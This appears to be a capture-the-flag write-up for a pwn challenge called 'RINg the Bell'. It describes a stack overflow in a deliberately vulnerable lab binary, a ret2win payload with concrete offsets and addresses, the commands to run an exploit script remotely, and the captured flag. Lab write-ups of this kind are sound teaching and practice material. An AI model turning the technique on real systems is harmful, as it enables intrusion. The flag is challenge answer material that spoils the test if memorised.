# RINg the Bell

## Category
Pwn

## Summary
`ring_the_bell` is a 64-bit Linux binary with NX, Full RELRO, no PIE, and no stack canary. The program reads `0x60` bytes into a `0x20` byte stack buffer in `main()`, giving a straightforward saved RIP overwrite at offset `40`. The binary includes a hidden `bell()` function at `0x40176d` that calls `execl("/bin/sh", "sh", NULL)`, so the exploit is a direct ret2win.

## Steps
1. Triage the binary:
   - ELF amd64, dynamically linked, not stripped.
   - Full RELRO, NX enabled, no PIE, no canary.
2. Inspect `main()` and identify the vulnerable read:
   - buffer at `rbp - 0x20`
   - `read(0, buf, 0x60)`
   - saved RIP offset: `0x20 + 0x8 = 40`
3. Locate the win function:
   - `bell()` at `0x40176d`
   - executes `/bin/sh` via `execl()`
4. Build payload:
   - `b"A" * 40`
   - `ret` gadget at `0x40101a` for stack alignment
   - `bell()` address at `0x40176d`
   - pad to `0x60` bytes so later shell commands are not consumed by the original `read()`

## Reproduce
Local proof of shell:

```bash
cd "/home/kali/Documents/CNCC-2026/HTB_CTF/RINg the Bell"
python3 -m py_compile exploit.py
./exploit.py --cmd 'echo SHELL_OK; id; echo __DONE__'
```

Remote flag extraction:

```bash
cd "/home/kali/Documents/CNCC-2026/HTB_CTF/RINg the Bell"
./exploit.py <host> <port>
```

## Flag
Remote flag:

```text
HTB{R1ng4_R1ng4_R1111111nG_789e1d429126479294131b23f0ac6ed8}
```
